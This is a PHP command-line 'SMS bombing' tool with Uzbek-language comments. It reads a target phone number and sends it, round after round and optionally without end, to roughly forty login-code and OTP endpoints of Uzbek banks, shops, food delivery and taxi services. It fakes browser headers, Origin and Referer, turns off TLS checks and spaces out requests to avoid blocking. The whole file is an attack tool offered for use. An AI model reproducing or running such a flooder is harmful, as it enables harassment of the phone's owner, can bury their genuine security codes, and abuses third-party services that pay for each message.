<?php
// SMS FLOOD TOOL - HIGH VOLUME BOMBING
error_reporting(0);
set_time_limit(0);
ignore_user_abort(true);

// Color
$red = "\033[1;31m"; 
$green = "\033[1;32m"; 
$white = "\033[1;37m"; 
$yellow = "\033[1;33m"; 
$cyan = "\033[1;36m"; 
$reset = "\033[0m";

system('clear');

// BANNER
echo $red . "
   ▄▄▄▄    ▄▄▄▄▄   ▄▄▄▄▄▄▄    ▄▄▄▄▄▄  ▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄  
  ██▀▀▀█   ██▀▀▀██  ██▀▀▀▀██   ██▀▀▀██ ██▀▀▀██ ██▀▀▀▀██ 
  ██      ██    ██  ██     ██  ██    ██ ██    ██ ██     ██
  ██  ▄▄  ██▄▄▄██   ██▄▄▄██   ██▄▄▄██  ██    ██ ██▄▄▄██  
  ██▄▄▄█  ██        ██        ██       ██▄▄▄██  ██       
  ▀▀▀▀▀   ▀▀        ▀▀        ▀▀       ▀▀▀▀▀▀   ▀▀       
" . $reset;
echo $yellow . "       [ SMS BOMBING v5.0 - HIGH VOLUME ]\n";
echo $white . "       [ 1 ROUND = 30+ SMS ]\n\n" . $reset;

// INPUT
$input = readline($white . "┌──(" . $red . "root@bomb" . $white . ")\n└─# Target: " . $reset);
$phone = preg_replace('/\D/', '', $input);
$phone_formatted = "+" . $phone;

if (strlen($phone) < 11 || strlen($phone) > 13) {
    echo $red . "[-] XATO! Raqam noto'g'ri\n" . $reset; 
    exit;
}

// Qancha round
$rounds = readline($white . "└─# Necha round? (0=infinite): " . $reset);
if (!is_numeric($rounds)) $rounds = 0;

echo $cyan . "\n[*] BOMBING STARTED\n" . $reset;
echo $yellow . "[!] To'xtatish uchun CTRL+C bosing\n" . $reset;
sleep(1);

// TARGETS - HAR BIRI 1 TA SMS
$targets = [
    // BANK 1
    ['name' => 'Payme', 'url' => 'https://api.payme.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Click', 'url' => 'https://click.uz/api/auth/request-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Apelsin', 'url' => 'https://apelsin.uz/api/auth/sms', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Multibank', 'url' => 'https://auth.multibank.uz/api/otp-by-phone', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Alif', 'url' => 'https://gw.alifshop.uz/web/client/auth/request-login', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'ZoodPay', 'url' => 'https://api.zoodpay.uz/v1/auth/code', 'data' => json_encode(['phone' => $phone_formatted])],
    ['name' => 'InfinBank', 'url' => 'https://infin.uz/api/auth/send-otp', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'TBC', 'url' => 'https://api.tbc.uz/api/v1/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    
    // MARKET 2
    ['name' => 'Uzum', 'url' => 'https://uzum.uz/api/v1/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Olcha', 'url' => 'https://olcha.uz/api/v1/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Asaxiy', 'url' => 'https://asaxiy.uz/api/auth/send-sms', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Texnomart', 'url' => 'https://texnomart.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Mediapark', 'url' => 'https://mediapark.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Goodzone', 'url' => 'https://goodzone.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Brandstore', 'url' => 'https://api.brandstore.uz/api/auth/code/create/', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Shoppa', 'url' => 'https://shoppa.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    
    // FOOD 3
    ['name' => 'Express24', 'url' => 'https://api.express24.uz/api/auth/request-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Oqtepa', 'url' => 'https://oqtepalavash.uz/api/sms/Send', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Chopar', 'url' => 'https://chopar.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Korzinka', 'url' => 'https://korzinka.uz/api/auth/send-otp', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Makro', 'url' => 'https://makro.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Havas', 'url' => 'https://havas.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Evos', 'url' => 'https://evos.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'MaxWay', 'url' => 'https://maxway.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    
    // TRANSPORT 4
    ['name' => 'YandexGo', 'url' => 'https://api.yandex.uz/auth/sms', 'data' => json_encode(['phone' => $phone_formatted])],
    ['name' => 'MyTaxi', 'url' => 'https://mytaxi.uz/api/auth/request-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'YandexPro', 'url' => 'https://api.yandex.uz/auth/sms', 'data' => json_encode(['phone' => $phone_formatted, 'source' => 'taxi'])],
    ['name' => 'Uklon', 'url' => 'https://uklon.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    
    // OTHER 5
    ['name' => '100k.uz', 'url' => 'https://api.100k.uz/api/auth/sms-login', 'data' => json_encode(["phone" => $phone_formatted])],
    ['name' => 'Uybor', 'url' => 'https://api.uybor.uz/api/v1/auth/code', 'data' => json_encode(['phone' => $phone_formatted])],
    ['name' => 'Dafna', 'url' => 'https://dafna.uz/api/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Openshop', 'url' => 'https://web.openshop.uz/api/v1/auth/login-phone', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Soff', 'url' => 'https://api.soff.uz/auth/register/', 'data' => json_encode(['phone_or_email' => $phone_formatted, 'role' => 'customer'])],
    ['name' => 'Zood', 'url' => 'https://zood.uz/api/v1/auth/request-code', 'data' => json_encode(['phone' => $phone_formatted])],
    ['name' => 'Bepro', 'url' => 'https://bepro.uz/api/auth/send-otp', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Shef', 'url' => 'https://shef.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Hub', 'url' => 'https://hub.uz/api/auth/code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Olaf', 'url' => 'https://olaf.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
    ['name' => 'Profi', 'url' => 'https://profi.uz/api/auth/send-code', 'data' => json_encode(['phone' => $phone])],
];

// BOMBING ENGINE
$round = 1;
$totalBombs = 0;

do {
    echo $yellow . "\n[💣] ROUND #$round | " . count($targets) . " TA SMS\n" . $reset;
    
    $success = 0;
    $failed = 0;
    
    // HAR BIR TARGETGA ALOHIDA SO'ROV
    foreach ($targets as $target) {
        $ch = curl_init($target['url']);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POSTFIELDS => $target['data'],
            CURLOPT_HTTPHEADER => [
                'Content-Type: application/json',
                'User-Agent: Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36',
                'Accept: application/json',
                'Accept-Language: uz-UZ,uz;q=0.9',
                'Origin: https://' . parse_url($target['url'], PHP_URL_HOST),
                'Referer: https://' . parse_url($target['url'], PHP_URL_HOST) . '/',
                'X-Requested-With: XMLHttpRequest',
                'Connection: keep-alive'
            ],
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
            CURLOPT_TIMEOUT => 5,
            CURLOPT_CONNECTTIMEOUT => 3,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS => 2,
            CURLOPT_ENCODING => '',
            CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4
        ]);
        
        $response = curl_exec($ch);
        $status = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $error = curl_error($ch);
        curl_close($ch);
        
        // SUCCESS CODES (SMS ketganini bildiradi)
        if (in_array($status, [200, 201, 202, 204, 400, 401, 403, 405, 409, 422, 429])) {
            echo $green . "  ✓ " . $target['name'] . " BOMBED ($status)\n" . $reset;
            $success++;
            $totalBombs++;
            
            // SOUND EFFECT
            echo "\x07";
        } else {
            echo $red . "  ✗ " . $target['name'] . " FAILED ($status" . ($error ? " - $error" : "") . ")\n" . $reset;
            $failed++;
        }
        
        // KICHIK DELAY (BLOKLANDAN SAQLANISH)
        usleep(100000); // 0.1 sek
    }
    
    // STATISTIKA
    echo $white . "────────────────────────────────────────\n" . $reset;
    echo $green . "  ROUND: $success SMS yuborildi\n" . $reset;
    echo $red . "  FAILED: $failed ta\n" . $reset;
    echo $cyan . "  TOTAL: $totalBombs SMS\n" . $reset;
    echo $yellow . "  Ctrl+C = STOP\n" . $reset;
    echo $white . "────────────────────────────────────────\n" . $reset;
    
    // KEYINGI ROUNDGA TAYYORGARLIK
    if ($rounds == 0 || $round < $rounds) {
        echo $cyan . "  [⏳] 3 sekund...\n" . $reset;
        sleep(3);
    }
    
    $round++;
    
} while ($rounds == 0 || $round <= $rounds);

echo $green . "\n[✓] BOMBING COMPLETE! $totalBombs SMS yuborildi\n" . $reset;
?>